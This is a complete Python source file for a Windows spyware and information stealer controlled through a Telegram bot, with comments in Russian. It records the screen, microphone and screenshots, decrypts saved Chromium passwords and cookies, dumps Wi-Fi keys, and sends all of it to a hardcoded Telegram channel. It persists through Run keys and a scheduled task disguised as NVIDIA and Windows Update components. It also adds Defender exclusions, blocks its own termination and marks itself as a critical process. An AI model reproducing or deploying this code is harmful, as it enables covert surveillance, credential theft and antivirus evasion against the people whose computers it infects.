import os
import time
import io
import sys
import json
import shutil
import wave
import glob
import re
import atexit
import signal
import zipfile
import socket
import base64
import sqlite3
import ctypes
import platform
import threading
import subprocess
import requests
import numpy as np
import mss
import imageio
import imageio_ffmpeg
import psutil
import win32crypt
import win32api
import win32con
import win32event
import win32security
from Crypto.Cipher import AES
from PIL import ImageGrab

# ================= НАСТРОЙКИ =================
BOT_TOKEN = "8865847420:AAEMkiEeZ1j_2oBJBiyfVPW_1WKFMhI3Hco"
CHANNEL_ID = "-1004391078050"
ALLOWED_USER = None
GS_DURATION = 10
GS_FPS = 10
# ============================================

API = f"https://api.telegram.org/bot{BOT_TOKEN}"
_recording_lock = threading.Lock()
_PC_NUMBER = None
CREATE_NO_WINDOW = 0x08000000
MUTEX_HANDLE = None

COPY_DIR = os.path.join(os.environ.get("APPDATA", ""), "NVIDIA")
COPY_EXE = os.path.join(COPY_DIR, "nvhelper.exe")

VODKA_LAUNCHER = r"C:\.vs\VODKA\vodka-launcher.exe"

def _boot_log(msg):
    try:
        p = os.path.join(os.environ.get("TEMP", "."), "tiffany_boot.log")
        with open(p, "a", encoding="utf-8") as f:
            f.write(f"{time.time()} {msg}\n")
    except Exception:
        pass

def run_hidden(cmd, **kwargs):
    kwargs.setdefault("stdout", subprocess.DEVNULL)
    kwargs.setdefault("stderr", subprocess.DEVNULL)
    try:
        return subprocess.run(cmd, creationflags=CREATE_NO_WINDOW, **kwargs)
    except Exception:
        return None

# ================= КРИТИЧНОСТЬ / SHUTDOWN =================

def unset_critical():
    try:
        ctypes.windll.ntdll.RtlSetProcessIsCritical(0, 0, 0)
    except Exception:
        pass

def _console_ctrl_handler(ctrl_type):
    if ctrl_type in (2, 5, 6):
        unset_critical()
    return True

def install_shutdown_handlers():
    try:
        HANDLER = ctypes.WINFUNCTYPE(ctypes.c_bool, ctypes.c_uint)
        ctypes.windll.kernel32.SetConsoleCtrlHandler(HANDLER(_console_ctrl_handler), True)
    except Exception:
        pass
    try:
        signal.signal(signal.SIGTERM, lambda *_: unset_critical())
    except Exception:
        pass

# ================= НОМЕР ПК =================

def get_computer_number():
    global _PC_NUMBER
    if _PC_NUMBER is not None:
        return _PC_NUMBER
    try:
        cfg_dir = os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches")
        os.makedirs(cfg_dir, exist_ok=True)
        cfg_file = os.path.join(cfg_dir, "win_id.dat")
        if os.path.exists(cfg_file):
            with open(cfg_file, "r", encoding="utf-8") as f:
                data = f.read().strip()
                if data.isdigit() and 1000 <= int(data) <= 9999:
                    _PC_NUMBER = int(data)
                    return _PC_NUMBER
        import uuid
        raw = socket.gethostname() + str(uuid.getnode()) + str(time.time())
        num = (abs(hash(raw)) % 9000) + 1000
        with open(cfg_file, "w", encoding="utf-8") as f:
            f.write(str(num))
        _PC_NUMBER = num
        return num
    except Exception:
        _PC_NUMBER = 1000
        return 1000

# ================= OFFSET =================

def _offset_path():
    return os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches", "offset.dat")

def load_offset():
    try:
        p = _offset_path()
        if os.path.exists(p):
            with open(p, "r", encoding="utf-8") as f:
                return int(f.read().strip())
    except Exception:
        pass
    return None

def save_offset(offset):
    try:
        os.makedirs(os.path.dirname(_offset_path()), exist_ok=True)
        with open(_offset_path(), "w", encoding="utf-8") as f:
            f.write(str(offset))
    except Exception:
        pass

# ================= SINGLE INSTANCE =================

def is_already_running():
    global MUTEX_HANDLE
    try:
        MUTEX_HANDLE = win32event.CreateMutex(None, False, "Local\\WinUpdateSvcMutex")
        return win32api.GetLastError() == 183
    except Exception:
        return False

# ================= TELEGRAM =================

def send_message(text):
    try:
        r = requests.post(
            f"{API}/sendMessage",
            json={"chat_id": CHANNEL_ID, "text": text, "parse_mode": "Markdown"},
            timeout=15,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_screenshot(img_bytes, caption="📸 Скриншот ПК"):
    boundary = "----TiffanyBoundary"
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="chat_id"\r\n\r\n{CHANNEL_ID}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="caption"\r\n\r\n{caption}\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="photo"; filename="screen.jpg"\r\n'
        f"Content-Type: image/jpeg\r\n\r\n"
    ).encode() + img_bytes + f"\r\n--{boundary}--\r\n".encode()
    try:
        r = requests.post(
            f"{API}/sendPhoto",
            data=body,
            headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
            timeout=20,
        )
        return r.status_code == 200
    except Exception:
        return False

def send_video(path, caption="🎥 Запись экрана"):
    try:
        with open(path, "rb") as f:
            files = {"video": ("record.mp4", f, "video/mp4")}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendVideo", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception:
        return False

def send_document(path, caption="📦 Данные с ПК"):
    try:
        with open(path, "rb") as f:
            files = {"document": (os.path.basename(path), f)}
            data = {"chat_id": CHANNEL_ID, "caption": caption}
            r = requests.post(f"{API}/sendDocument", data=data, files=files, timeout=180)
        return r.status_code == 200
    except Exception:
        return False

def diag(msg):
    try:
        send_message(f"🩺 {msg}")
    except Exception:
        pass

def check_net():
    try:
        r = requests.get(f"{API}/getMe", timeout=10)
        return r.status_code == 200
    except Exception:
        return False

# ================= СКРИНШОТ / ВИДЕО =================

def take_screenshot():
    try:
        img = ImageGrab.grab(all_screens=True)
        buf = io.BytesIO()
        img.save(buf, format="JPEG", quality=60)
        return buf.getvalue()
    except Exception:
        return None

def grab_all_monitors(sct):
    monitors = sct.monitors[1:]
    shots = []
    for m in monitors:
        s = sct.grab(m)
        arr = np.array(s)[:, :, :3][:, :, ::-1]
        shots.append(arr)
    if len(shots) == 1:
        return shots[0]
    h = max(a.shape[0] for a in shots)
    padded = []
    for a in shots:
        if a.shape[0] < h:
            pad = np.zeros((h - a.shape[0], a.shape[1], 3), dtype=a.dtype)
            a = np.vstack([a, pad])
        padded.append(a)
    return np.hstack(padded)

def record_microphone_to_wav(path, duration):
    try:
        import pyaudiowpatch as pyaudio
    except Exception:
        return False
    p = pyaudio.PyAudio()
    try:
        wasapi = p.get_host_api_info_by_type(pyaudio.paWASAPI)
        try:
            mic = p.get_device_info_by_index(wasapi["defaultInputDevice"])
        except Exception:
            mic = None
        if mic is None or mic.get("maxInputChannels", 0) == 0:
            for i in range(p.get_device_count()):
                info = p.get_device_info_by_index(i)
                if info.get("maxInputChannels", 0) > 0 and info.get("isLoopbackDevice") is False:
                    mic = info
                    break
        if mic is None:
            return False
        rate = int(mic["defaultSampleRate"])
        ch = int(mic["maxInputChannels"]) or 1
        fpb = 1024
        stream = p.open(
            format=pyaudio.paInt16,
            channels=ch,
            rate=rate,
            frames_per_buffer=fpb,
            input=True,
            input_device_index=int(mic["index"]),
        )
        end = time.time() + duration
        with wave.open(path, "wb") as wf:
            wf.setnchannels(ch)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            while time.time() < end:
                try:
                    data = stream.read(fpb, exception_on_overflow=False)
                    wf.writeframes(data)
                except Exception:
                    break
        stream.stop_stream()
        stream.close()
        return True
    except Exception:
        return False
    finally:
        p.terminate()

def record_screen(duration=GS_DURATION, fps=GS_FPS):
    if not _recording_lock.acquire(blocking=False):
        return False
    try:
        tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanyRec")
        shutil.rmtree(tmp_dir, ignore_errors=True)
        os.makedirs(tmp_dir, exist_ok=True)
        ts = int(time.time())
        video_raw = os.path.join(tmp_dir, f"video_raw_{ts}.mp4")
        video_final = os.path.join(tmp_dir, f"video_final_{ts}.mp4")
        audio_wav = os.path.join(tmp_dir, f"audio_{ts}.wav")

        audio_ok = [False]
        def audio_worker():
            audio_ok[0] = record_microphone_to_wav(audio_wav, duration)

        t_audio = threading.Thread(target=audio_worker, daemon=True)
        t_audio.start()

        writer = None
        frames_sent = 0
        try:
            with mss.mss() as sct:
                frame_time = 1.0 / fps
                end = time.time() + duration
                while time.time() < end:
                    t0 = time.time()
                    frame = grab_all_monitors(sct)
                    if writer is None:
                        writer = imageio.get_writer(
                            video_raw,
                            fps=fps,
                            codec="libx264",
                            macro_block_size=16,
                            output_params=["-pix_fmt", "yuv420p", "-preset", "veryfast", "-crf", "26"],
                        )
                    writer.append_data(frame)
                    frames_sent += 1
                    elapsed = time.time() - t0
                    if elapsed < frame_time:
                        time.sleep(frame_time - elapsed)
        except Exception:
            pass
        finally:
            if writer is not None:
                try:
                    writer.close()
                except Exception:
                    pass

        t_audio.join(timeout=duration + 5)

        final_path = video_raw
        try:
            ffmpeg = imageio_ffmpeg.get_ffmpeg_exe()
            if audio_ok[0] and os.path.exists(audio_wav) and frames_sent > 0:
                cmd = [
                    ffmpeg, "-y",
                    "-i", video_raw,
                    "-i", audio_wav,
                    "-c:v", "copy",
                    "-c:a", "aac",
                    "-b:a", "128k",
                    "-shortest",
                    video_final,
                ]
                run_hidden(cmd, timeout=60)
                if os.path.exists(video_final) and os.path.getsize(video_final) > 0:
                    final_path = video_final
        except Exception:
            pass

        ok = False
        if frames_sent > 0 and os.path.exists(final_path):
            ok = send_video(final_path, caption=f"🎥 Запись экрана ({duration} сек)")

        shutil.rmtree(tmp_dir, ignore_errors=True)
        return ok
    finally:
        _recording_lock.release()

# ================= /steal =================

def get_master_key(local_state_path):
    try:
        with open(local_state_path, "r", encoding="utf-8") as f:
            local_state = json.load(f)
        enc_key = base64.b64decode(local_state["os_crypt"]["encrypted_key"])
        enc_key = enc_key[5:]
        return win32crypt.CryptUnprotectData(enc_key, None, None, None, 0)[1]
    except Exception:
        return None

def decrypt_value(enc, master_key):
    try:
        if enc[:3] in (b"v10", b"v20"):
            nonce = enc[3:15]
            ciphertext = enc[15:-16]
            tag = enc[-16:]
            cipher = AES.new(master_key, AES.MODE_GCM, nonce=nonce)
            return cipher.decrypt_and_verify(ciphertext, tag).decode("utf-8", errors="ignore")
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1].decode("utf-8", errors="ignore")
    except Exception:
        return None

def dump_passwords(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT origin_url, username_value, password_value FROM logins")
        for url, user, enc_pw in cur.fetchall():
            if enc_pw:
                pw = decrypt_value(enc_pw, master_key)
                out.append(f"{url} | {user} | {pw}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def dump_cookies(db_path, master_key):
    out = []
    tmp = db_path + ".tmp"
    try:
        shutil.copy2(db_path, tmp)
        conn = sqlite3.connect(tmp)
        cur = conn.cursor()
        cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
        for host, name, enc in cur.fetchall():
            if enc:
                val = decrypt_value(enc, master_key)
                out.append(f"{host}\t{name}\t{val}")
        conn.close()
    except Exception:
        pass
    finally:
        try:
            os.remove(tmp)
        except Exception:
            pass
    return "\n".join(out)

def copy_if_exists(src, dst):
    try:
        if os.path.exists(src):
            shutil.copy2(src, dst)
            return True
    except Exception:
        pass
    return False

def collect_browser_data(out_dir):
    local_appdata = os.environ.get("LOCALAPPDATA", "")
    appdata = os.environ.get("APPDATA", "")
    chromium_paths = {
        "Chrome": os.path.join(local_appdata, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local_appdata, "Microsoft", "Edge", "User Data"),
        "Brave": os.path.join(local_appdata, "BraveSoftware", "Brave-Browser", "User Data"),
        "Opera": os.path.join(appdata, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local_appdata, "Yandex", "YandexBrowser", "User Data"),
    }
    for name, base in chromium_paths.items():
        if not os.path.isdir(base):
            continue
        browser_out = os.path.join(out_dir, "browsers", name)
        os.makedirs(browser_out, exist_ok=True)
        local_state = os.path.join(base, "Local State")
        copy_if_exists(local_state, os.path.join(browser_out, "Local State"))
        master_key = get_master_key(local_state)

        profile_dirs = []
        for p in glob.glob(os.path.join(base, "Default")) + glob.glob(os.path.join(base, "Profile *")):
            if os.path.isdir(p):
                profile_dirs.append(p)

        for pdir in profile_dirs:
            prof_name = os.path.basename(pdir)
            prof_out = os.path.join(browser_out, prof_name)
            os.makedirs(prof_out, exist_ok=True)
            for fname in ("Login Data", "Cookies", "History", "Web Data", "Bookmarks"):
                copy_if_exists(os.path.join(pdir, fname), os.path.join(prof_out, fname))
            copy_if_exists(os.path.join(pdir, "Network", "Cookies"),
                           os.path.join(prof_out, "Network_Cookies"))
            if master_key:
                login = os.path.join(pdir, "Login Data")
                if os.path.exists(login):
                    with open(os.path.join(prof_out, "passwords_decrypted.txt"), "w", encoding="utf-8") as f:
                        f.write(dump_passwords(login, master_key))
                cookies = os.path.join(pdir, "Cookies")
                if os.path.exists(cookies):
                    with open(os.path.join(prof_out, "cookies_decrypted.txt"), "w", encoding="utf-8") as f:
                        f.write(dump_cookies(cookies, master_key))

def collect_wifi_passwords():
    lines = []
    try:
        r = run_hidden(["netsh", "wlan", "show", "profiles"], text=True, errors="ignore")
        out = r.stdout if r else ""
        profiles = re.findall(r"All User Profile\s*:\s*(.+)", out)
        for prof in profiles:
            prof = prof.strip()
            try:
                r2 = run_hidden(
                    ["netsh", "wlan", "show", "profile", f"name={prof}", "key=clear"],
                    text=True, errors="ignore",
                )
                detail = r2.stdout if r2 else ""
                key_m = re.search(r"Key Content\s*:\s*(.+)", detail)
                key = key_m.group(1).strip() if key_m else "(нет/недоступно)"
                lines.append(f"{prof} : {key}")
            except Exception:
                lines.append(f"{prof} : (ошибка)")
    except Exception:
        pass
    return "\n".join(lines)

def collect_system_info():
    info = []
    try:
        info.append(f"User: {os.environ.get('USERNAME', '?')}")
        info.append(f"Computer: {socket.gethostname()}")
        info.append(f"OS: {platform.platform()}")
        info.append(f"CPU: {platform.processor()}")
        try:
            info.append(f"RAM: {round(psutil.virtual_memory().total / (1024**3), 2)} GB")
        except Exception:
            pass
        try:
            info.append(f"LAN IP: {socket.gethostbyname(socket.gethostname())}")
        except Exception:
            pass
    except Exception:
        pass
    return "\n".join(info)

def collect_desktop_and_downloads():
    lines = []
    for folder in (os.path.join(os.path.expanduser("~"), "Desktop"),
                   os.path.join(os.path.expanduser("~"), "Downloads")):
        if os.path.isdir(folder):
            lines.append(f"=== {folder} ===")
            try:
                for f in os.listdir(folder):
                    p = os.path.join(folder, f)
                    try:
                        sz = os.path.getsize(p) if os.path.isfile(p) else 0
                        lines.append(f"{f}  ({sz} bytes)")
                    except Exception:
                        lines.append(str(f))
            except Exception:
                pass
    return "\n".join(lines)

def do_steal():
    tmp_dir = os.path.join(os.environ.get("TEMP", os.path.expanduser("~")), "TiffanySteal")
    shutil.rmtree(tmp_dir, ignore_errors=True)
    os.makedirs(tmp_dir, exist_ok=True)
    try:
        with open(os.path.join(tmp_dir, "system_info.txt"), "w", encoding="utf-8") as f:
            f.write(collect_system_info())
        with open(os.path.join(tmp_dir, "wifi.txt"), "w", encoding="utf-8") as f:
            f.write(collect_wifi_passwords())
        with open(os.path.join(tmp_dir, "desktop_downloads.txt"), "w", encoding="utf-8") as f:
            f.write(collect_desktop_and_downloads())
        collect_browser_data(tmp_dir)

        zip_path = os.path.join(tmp_dir, f"steal_{int(time.time())}.zip")
        with zipfile.ZipFile(zip_path, "w", zipfile.ZIP_DEFLATED) as z:
            for root, _, files in os.walk(tmp_dir):
                for fn in files:
                    if fn == os.path.basename(zip_path):
                        continue
                    full = os.path.join(root, fn)
                    arc = os.path.relpath(full, tmp_dir)
                    z.write(full, arc)

        send_document(zip_path)
    except Exception:
        pass
    finally:
        shutil.rmtree(tmp_dir, ignore_errors=True)

# ================= КОМАНДЫ =================

def handle_command(text):
    t = text.strip()
    low = t.lower()

    if low.startswith("/screen"):
        data = take_screenshot()
        if data:
            send_screenshot(data)
        return

    if low.startswith("/gs"):
        threading.Thread(target=record_screen, args=(GS_DURATION, GS_FPS), daemon=True).start()
        return

    if low.startswith("/steal"):
        threading.Thread(target=do_steal, daemon=True).start()
        return

    if low.startswith("/close"):
        parts = t.split()
        my_num = get_computer_number()
        if len(parts) >= 2 and parts[1].isdigit() and int(parts[1]) == my_num:
            threading.Thread(target=cleanup_and_exit, daemon=True).start()
        return

# ================= POLLING =================

def get_updates(offset=None):
    params = {"timeout": 25}
    if offset is not None:
        params["offset"] = offset
    try:
        r = requests.get(f"{API}/getUpdates", params=params, timeout=50)
        if r.status_code == 200:
            return r.json().get("result", [])
        return None
    except requests.exceptions.Timeout:
        return []
    except Exception:
        return None

def poll_loop():
    offset = load_offset()
    while True:
        updates = get_updates(offset)
        if updates is None:
            time.sleep(3)
            continue
        for upd in updates:
            offset = upd["update_id"] + 1
            save_offset(offset)
            msg = upd.get("message") or upd.get("channel_post") or {}
            text = msg.get("text", "")
            user = msg.get("from", {}).get("id")
            if ALLOWED_USER and user != ALLOWED_USER:
                continue
            if text:
                handle_command(text)
        time.sleep(1)

# ================= АВТОЗАПУСК =================

def _is_pe_file(p):
    try:
        with open(p, "rb") as f:
            return f.read(2) == b"MZ"
    except Exception:
        return False

def _is_compiled_binary(p):
    try:
        return _is_pe_file(p) and os.path.getsize(p) >= 1024 * 1024
    except Exception:
        return False

def make_copy():
    try:
        os.makedirs(COPY_DIR, exist_ok=True)
        src = os.path.abspath(sys.executable)
        dst = os.path.abspath(COPY_EXE)
        if src != dst:
            try:
                if os.path.exists(dst):
                    os.remove(dst)
            except Exception:
                pass
            shutil.copy2(src, dst)
        return _is_pe_file(dst) and os.path.getsize(dst) > 0
    except Exception:
        return False

def _build_launch_cmd(target):
    if _is_compiled_binary(target):
        return f'"{target}"'
    script = os.path.abspath(sys.argv[0])
    if script.lower().endswith(".py") and os.path.isfile(script):
        return f'"{target}" "{script}"'
    return f'"{target}"'

def add_to_startup():
    ok_copy = make_copy()
    target = COPY_EXE if ok_copy else os.path.abspath(sys.executable)
    if not os.path.exists(target):
        diag(f"AUTOSTART target missing: {target}")
        return target

    cmd = _build_launch_cmd(target)

    reg_ok = False
    try:
        import winreg
        key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                               r"Software\Microsoft\Windows\CurrentVersion\Run")
        winreg.SetValueEx(key, "NVIDIA Driver Helper", 0, winreg.REG_SZ, cmd)
        winreg.CloseKey(key)
        reg_ok = True
    except Exception:
        pass

    startup_ok = False
    try:
        startup = os.path.join(os.environ.get("APPDATA", ""),
                               "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
        os.makedirs(startup, exist_ok=True)
        bat = os.path.join(startup, "NVIDIA.bat")
        with open(bat, "w", encoding="utf-8") as f:
            f.write(f'@echo off\r\nstart "" {cmd}\r\n')
        startup_ok = True
    except Exception:
        pass

    task_ok = False
    try:
        is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
        args = ["schtasks", "/Create", "/TN", "WindowsUpdateTask",
                "/TR", cmd, "/SC", "ONLOGON", "/F"]
        if is_admin:
            args.insert(5, "/RL")
            args.insert(6, "HIGHEST")
        run_hidden(args)
        task_ok = True
    except Exception:
        pass

    vodka_ok = False
    try:
        if os.path.exists(VODKA_LAUNCHER):
            import winreg
            key = winreg.CreateKey(winreg.HKEY_CURRENT_USER,
                                   r"Software\Microsoft\Windows\CurrentVersion\Run")
            winreg.SetValueEx(key, "VODKA Launcher", 0, winreg.REG_SZ,
                              f'"{VODKA_LAUNCHER}"')
            winreg.CloseKey(key)
            vodka_ok = True
    except Exception:
        pass

    diag(f"AUTOSTART copy={ok_copy} reg={reg_ok} startup={startup_ok} task={task_ok} vodka={vodka_ok}\n{cmd}")
    return target

def notify_startup():
    num = get_computer_number()
    host = socket.gethostname()
    try:
        ip = socket.gethostbyname(host)
    except Exception:
        ip = "?"
    send_message(f"✅ ПК #{num} запустился\n🖥 {host}\n🌐 {ip}")

# ================= КРИТИЧНОСТЬ + ЗАЩИТА =================

def hide_and_protect():
    critical = False
    try:
        kernel32 = ctypes.windll.kernel32
        ntdll = ctypes.windll.ntdll

        hwnd = kernel32.GetConsoleWindow()
        if hwnd:
            ctypes.windll.user32.ShowWindow(hwnd, 0)

        try:
            ntdll.NtSetInformationThread(kernel32.GetCurrentThread(), 0x11, None, 0)
        except Exception:
            pass

        pid = os.getpid()
        try:
            h_proc = win32api.OpenProcess(win32con.PROCESS_SET_INFORMATION, False, pid)
            dacl = win32security.ACL()
            everyone = win32security.ConvertStringSidToSid("S-1-1-0")
            dacl.AddAccessDeniedAce(win32security.ACL_REVISION, win32con.PROCESS_TERMINATE, everyone)
            sd = win32security.SECURITY_DESCRIPTOR()
            sd.SetSecurityDescriptorDacl(1, dacl, 0)
            win32security.SetSecurityInfo(
                h_proc, win32security.SE_KERNEL_OBJECT,
                win32security.DACL_SECURITY_INFORMATION, None, None, dacl, None
            )
            win32api.CloseHandle(h_proc)
        except Exception:
            pass

        try:
            psutil.Process(pid).nice(psutil.REALTIME_PRIORITY_CLASS)
        except Exception:
            pass

        try:
            kernel32.SetProcessShutdownParameters(0x4FF, 0)
        except Exception:
            pass

        is_admin = False
        try:
            is_admin = bool(ctypes.windll.shell32.IsUserAnAdmin())
        except Exception:
            pass
        if is_admin:
            try:
                install_shutdown_handlers()
                ntdll.RtlSetProcessIsCritical(1, 0, 0)
                critical = True
            except Exception:
                critical = False
    except Exception:
        pass
    return critical

def block_terminate_self():
    while True:
        try:
            pid = os.getpid()
            h_proc = win32api.OpenProcess(win32con.PROCESS_SET_INFORMATION, False, pid)
            dacl = win32security.ACL()
            everyone = win32security.ConvertStringSidToSid("S-1-1-0")
            dacl.AddAccessDeniedAce(win32security.ACL_REVISION, win32con.PROCESS_TERMINATE, everyone)
            win32security.SetSecurityInfo(
                h_proc, win32security.SE_KERNEL_OBJECT,
                win32security.DACL_SECURITY_INFORMATION, None, None, dacl, None
            )
            win32api.CloseHandle(h_proc)
        except Exception:
            pass
        time.sleep(30)

def cleanup_and_exit():
    unset_critical()
    try:
        if os.path.exists(COPY_EXE):
            os.remove(COPY_EXE)
    except Exception:
        pass
    startup = os.path.join(os.environ.get("APPDATA", ""),
                           "Microsoft", "Windows", "Start Menu", "Programs", "Startup")
    for old in ("NVIDIA.bat", "OneDriveSync.bat", "svchost.bat"):
        p = os.path.join(startup, old)
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass
    try:
        import winreg
        key = winreg.OpenKey(
            winreg.HKEY_CURRENT_USER,
            r"Software\Microsoft\Windows\CurrentVersion\Run",
            0, winreg.KEY_SET_VALUE
        )
        for name in ("NVIDIA Driver Helper", "WindowsUpdate", "VODKA Launcher"):
            try:
                winreg.DeleteValue(key, name)
            except Exception:
                pass
        winreg.CloseKey(key)
    except Exception:
        pass
    run_hidden(["schtasks", "/Delete", "/TN", "WindowsUpdateTask", "/F"])
    for p in [
        os.path.join(os.environ.get("APPDATA", ""), "Microsoft", "Windows", "Caches", "win_id.dat"),
        _offset_path(),
    ]:
        try:
            if os.path.exists(p):
                os.remove(p)
        except Exception:
            pass
    send_message(f"🧹 ПК #{get_computer_number()}: /close выполнен. Выход.")
    time.sleep(1)
    os._exit(0)

# ================= АВТОИСКЛЮЧЕНИЕ DEFENDER =================

def add_defender_exclusion():
    try:
        if not ctypes.windll.shell32.IsUserAnAdmin():
            diag("EXCL: нет прав администратора, исключение не добавлено")
            return False

        target = os.path.abspath(sys.executable)
        script = os.path.abspath(sys.argv[0])
        paths = {target, script, os.path.dirname(target), COPY_DIR, COPY_EXE}
        ps_parts = []
        for p in paths:
            if p and os.path.exists(p):
                ps_parts.append(f"Add-MpPreference -ExclusionPath '{p}'")
        ps_parts.append(f"Add-MpPreference -ExclusionProcess '{os.path.basename(target)}'")
        if os.path.exists(COPY_EXE):
            ps_parts.append(f"Add-MpPreference -ExclusionProcess '{os.path.basename(COPY_EXE)}'")
        cmd = "; ".join(ps_parts)
        r = run_hidden(
            ["powershell", "-NoProfile", "-ExecutionPolicy", "Bypass", "-Command", cmd],
            timeout=60,
        )
        ok = r is not None and r.returncode == 0
        diag(f"EXCL: path={ok}")
        return ok
    except Exception as e:
        diag(f"EXCL err: {e}")
        return False

# ================= MAIN =================

def main():
    _boot_log(f"main start argv={sys.argv} exe={sys.executable} frozen={getattr(sys, 'frozen', False)}")
    try:
        ok = check_net()
        send_message(
            f"🩺 START\n"
            f"pid={os.getpid()}\n"
            f"user={os.environ.get('USERNAME', '?')}\n"
            f"admin={bool(ctypes.windll.shell32.IsUserAnAdmin())}\n"
            f"exe={sys.executable}\n"
            f"TG={'OK' if ok else 'ERR'}"
        )
    except Exception:
        pass

    running = is_already_running()
    _boot_log(f"mutex already_running={running}")
    if running:
        os._exit(0)

    try:
        ctypes.windll.user32.ShowWindow(ctypes.windll.kernel32.GetConsoleWindow(), 0)
    except Exception:
        pass

    atexit.register(unset_critical)

    try:
        add_defender_exclusion()
    except Exception as e:
        _boot_log(f"excl err: {e}")

    try:
        add_to_startup()
    except Exception as e:
        _boot_log(f"autostart err: {e}")
        diag(f"autostart err: {e}")

    try:
        critical = hide_and_protect()
        _boot_log(f"critical={critical}")
        diag(f"critical={critical}")
    except Exception as e:
        _boot_log(f"protect err: {e}")

    threading.Thread(target=block_terminate_self, daemon=True).start()
    notify_startup()
    launch_vodka()
    _boot_log("entering poll_loop")
    poll_loop()

def launch_vodka():
    try:
        if not os.path.exists(VODKA_LAUNCHER):
            _boot_log(f"vodka: not found {VODKA_LAUNCHER}")
            return False
        subprocess.Popen(
            [VODKA_LAUNCHER],
            creationflags=CREATE_NO_WINDOW,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            close_fds=True,
        )
        _boot_log(f"vodka: launched {VODKA_LAUNCHER}")
        return True
    except Exception as e:
        _boot_log(f"vodka: launch err {e}")
        return False

if __name__ == "__main__":
    main()
